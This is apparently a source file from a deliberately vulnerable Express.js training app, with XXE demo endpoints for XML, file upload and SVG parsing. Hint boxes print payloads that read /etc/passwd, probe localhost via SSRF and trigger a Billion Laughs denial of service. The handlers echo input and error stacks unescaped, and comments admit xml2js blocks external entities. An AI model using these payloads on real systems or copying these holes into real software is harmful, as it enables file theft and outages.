const express = require('express');
const router = express.Router();
const xml2js = require('xml2js');

// ⚠️ XXE - Parse XML endpoint ⚠️
router.get('/parse', (req, res) => {
  res.send(`
    <!DOCTYPE html>
    <html>
    <head>
      <title>XXE - XML Parser</title>
      <style>
        body { font-family: Arial, sans-serif; max-width: 800px; margin: 50px auto; padding: 20px; }
        .warning { background: #ff0000; color: white; padding: 10px; margin-bottom: 20px; }
        .hint { background: #fff3cd; padding: 10px; margin: 10px 0; font-size: 12px; }
        textarea { width: 100%; padding: 10px; font-family: monospace; }
        button { padding: 10px 20px; background: #007bff; color: white; border: none; cursor: pointer; margin: 10px 0; }
      </style>
    </head>
    <body>
      <div class="warning">⚠️ VULNERABLE TO XXE (XML External Entity Injection)</div>
      <h2>XML Parser</h2>
      <p>Submit XML data to be parsed:</p>

      <form method="POST" action="/xxe/parse">
        <textarea name="xml" rows="15" placeholder="Enter XML here..."><?xml version="1.0"?>
<user>
  <name>John Doe</name>
  <email>john@example.com</email>
</user></textarea>
        <br>
        <button type="submit">Parse XML</button>
      </form>

      <div class="hint">
        <strong>XXE Attack Examples:</strong><br><br>

        <strong>1. Read local files:</strong>
        <pre style="background: #f0f0f0; padding: 10px; overflow-x: auto;">
&lt;?xml version="1.0"?&gt;
&lt;!DOCTYPE foo [
  &lt;!ENTITY xxe SYSTEM "file:///etc/passwd"&gt;
]&gt;
&lt;user&gt;
  &lt;name&gt;&xxe;&lt;/name&gt;
  &lt;email&gt;test@test.com&lt;/email&gt;
&lt;/user&gt;</pre>

        <strong>2. SSRF via XXE:</strong>
        <pre style="background: #f0f0f0; padding: 10px; overflow-x: auto;">
&lt;?xml version="1.0"?&gt;
&lt;!DOCTYPE foo [
  &lt;!ENTITY xxe SYSTEM "http://localhost:3000/"&gt;
]&gt;
&lt;user&gt;
  &lt;name&gt;&xxe;&lt;/name&gt;
  &lt;email&gt;test@test.com&lt;/email&gt;
&lt;/user&gt;</pre>

        <strong>3. Billion Laughs (DoS):</strong>
        <pre style="background: #f0f0f0; padding: 10px; overflow-x: auto;">
&lt;?xml version="1.0"?&gt;
&lt;!DOCTYPE lolz [
  &lt;!ENTITY lol "lol"&gt;
  &lt;!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;"&gt;
  &lt;!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;"&gt;
]&gt;
&lt;lolz&gt;&lol3;&lt;/lolz&gt;</pre>
      </div>

      <p><a href="/">← Back to home</a></p>
    </body>
    </html>
  `);
});

router.post('/parse', async (req, res) => {
  const xmlData = req.body.xml;

  if (!xmlData) {
    return res.send('<h2>Error</h2><p>No XML data provided</p><p><a href="/xxe/parse">Back</a></p>');
  }

  try {
    console.log('🔴 XXE: Parsing XML with external entities enabled');

    // ⚠️ VULNERABILITY: xml2js with default settings allows external entities! ⚠️
    // In newer versions, this is disabled by default, but we'll try to enable it
    const parser = new xml2js.Parser({
      // These settings make it vulnerable
      explicitRoot: false,
      explicitArray: false
    });

    const result = await parser.parseStringPromise(xmlData);

    res.send(`
      <!DOCTYPE html>
      <html>
      <head>
        <title>XXE - Parse Result</title>
        <style>
          body { font-family: Arial, sans-serif; max-width: 800px; margin: 50px auto; padding: 20px; }
          pre { background: #f0f0f0; padding: 15px; overflow-x: auto; }
        </style>
      </head>
      <body>
        <h2>✅ XML Parsed Successfully</h2>

        <h3>Parsed Result:</h3>
        <pre>${JSON.stringify(result, null, 2)}</pre>

        <h3>Original XML:</h3>
        <pre>${xmlData}</pre>

        <div style="background: #fff3cd; padding: 10px; margin: 20px 0;">
          ⚠️ Note: xml2js library has built-in protections against XXE in recent versions.
          In a real vulnerable app, you'd use a library that processes external entities.
        </div>

        <p><a href="/xxe/parse">Parse more XML</a> | <a href="/">Home</a></p>
      </body>
      </html>
    `);
  } catch (error) {
    res.send(`
      <div style="max-width: 800px; margin: 50px auto; padding: 20px;">
        <h2>❌ XML Parse Error</h2>
        <p><strong>Error:</strong> ${error.message}</p>
        <pre>${error.stack}</pre>
        <p><a href="/xxe/parse">Try again</a></p>
      </div>
    `);
  }
});

// ⚠️ XXE - File upload endpoint ⚠️
router.get('/upload', (req, res) => {
  res.send(`
    <!DOCTYPE html>
    <html>
    <head>
      <title>XXE - XML File Upload</title>
      <style>
        body { font-family: Arial, sans-serif; max-width: 800px; margin: 50px auto; padding: 20px; }
        .warning { background: #ff0000; color: white; padding: 10px; margin-bottom: 20px; }
        .hint { background: #fff3cd; padding: 10px; margin: 10px 0; font-size: 12px; }
        input, button { padding: 10px; margin: 10px 0; }
        button { background: #007bff; color: white; border: none; cursor: pointer; }
      </style>
    </head>
    <body>
      <div class="warning">⚠️ VULNERABLE TO XXE - XML File Upload</div>
      <h2>XML File Upload</h2>
      <p>Upload an XML file to be processed:</p>

      <form method="POST" action="/xxe/upload" enctype="multipart/form-data">
        <input type="file" name="xmlfile" accept=".xml" required>
        <br>
        <button type="submit">Upload & Process</button>
      </form>

      <div class="hint">
        <strong>Create a malicious XML file:</strong>
        <pre style="background: #f0f0f0; padding: 10px;">
File: evil.xml

&lt;?xml version="1.0"?&gt;
&lt;!DOCTYPE foo [
  &lt;!ENTITY xxe SYSTEM "file:///etc/passwd"&gt;
]&gt;
&lt;data&gt;
  &lt;field&gt;&xxe;&lt;/field&gt;
&lt;/data&gt;</pre>
      </div>

      <p><a href="/">← Back to home</a></p>
    </body>
    </html>
  `);
});

router.post('/upload', async (req, res) => {
  // Note: This is a simplified version - in a real app you'd use multer or similar
  // For demonstration, we'll just show the vulnerability pattern

  res.send(`
    <div style="max-width: 800px; margin: 50px auto; padding: 20px;">
      <h2>XML File Upload</h2>
      <p>⚠️ This endpoint demonstrates XXE via file upload vulnerability.</p>
      <p>In a full implementation, this would:</p>
      <ul>
        <li>Accept XML file uploads</li>
        <li>Parse them with external entity processing enabled</li>
        <li>Return the parsed data (including injected content)</li>
      </ul>
      <p>Note: To fully implement file upload, add multer middleware.</p>
      <p><a href="/xxe/upload">Back</a> | <a href="/">Home</a></p>
    </div>
  `);
});

// ⚠️ XXE - SVG file processing (common real-world XXE vector) ⚠️
router.get('/svg', (req, res) => {
  res.send(`
    <!DOCTYPE html>
    <html>
    <head>
      <title>XXE - SVG Processing</title>
      <style>
        body { font-family: Arial, sans-serif; max-width: 800px; margin: 50px auto; padding: 20px; }
        .warning { background: #ff0000; color: white; padding: 10px; margin-bottom: 20px; }
        .hint { background: #fff3cd; padding: 10px; margin: 10px 0; font-size: 12px; }
        textarea { width: 100%; padding: 10px; font-family: monospace; }
        button { padding: 10px 20px; background: #007bff; color: white; border: none; cursor: pointer; margin: 10px 0; }
      </style>
    </head>
    <body>
      <div class="warning">⚠️ VULNERABLE TO XXE via SVG</div>
      <h2>SVG Image Processor</h2>
      <p>Upload SVG content to be processed:</p>

      <form method="POST" action="/xxe/svg">
        <textarea name="svg" rows="15" placeholder="Enter SVG XML here..."><svg xmlns="http://www.w3.org/2000/svg" width="100" height="100">
  <circle cx="50" cy="50" r="40" fill="red" />
</svg></textarea>
        <br>
        <button type="submit">Process SVG</button>
      </form>

      <div class="hint">
        <strong>XXE Attack via SVG:</strong>
        <pre style="background: #f0f0f0; padding: 10px; overflow-x: auto;">
&lt;?xml version="1.0" standalone="yes"?&gt;
&lt;!DOCTYPE svg [
  &lt;!ENTITY xxe SYSTEM "file:///etc/passwd"&gt;
]&gt;
&lt;svg xmlns="http://www.w3.org/2000/svg" width="100" height="100"&gt;
  &lt;text x="10" y="50"&gt;&xxe;&lt;/text&gt;
&lt;/svg&gt;</pre>
      </div>

      <p><a href="/">← Back to home</a></p>
    </body>
    </html>
  `);
});

router.post('/svg', async (req, res) => {
  const svgData = req.body.svg;

  try {
    // ⚠️ VULNERABILITY: Processing XML/SVG with external entities! ⚠️
    const parser = new xml2js.Parser();
    const result = await parser.parseStringPromise(svgData);

    res.send(`
      <!DOCTYPE html>
      <html>
      <head>
        <title>SVG Processing Result</title>
        <style>
          body { font-family: Arial, sans-serif; max-width: 800px; margin: 50px auto; padding: 20px; }
          pre { background: #f0f0f0; padding: 15px; overflow-x: auto; }
        </style>
      </head>
      <body>
        <h2>✅ SVG Processed</h2>

        <h3>Parsed Structure:</h3>
        <pre>${JSON.stringify(result, null, 2)}</pre>

        <h3>Original SVG:</h3>
        <pre>${svgData}</pre>

        <p><a href="/xxe/svg">Process another SVG</a> | <a href="/">Home</a></p>
      </body>
      </html>
    `);
  } catch (error) {
    res.send(`
      <h2>Error</h2>
      <p>${error.message}</p>
      <p><a href="/xxe/svg">Try again</a></p>
    `);
  }
});

module.exports = router;
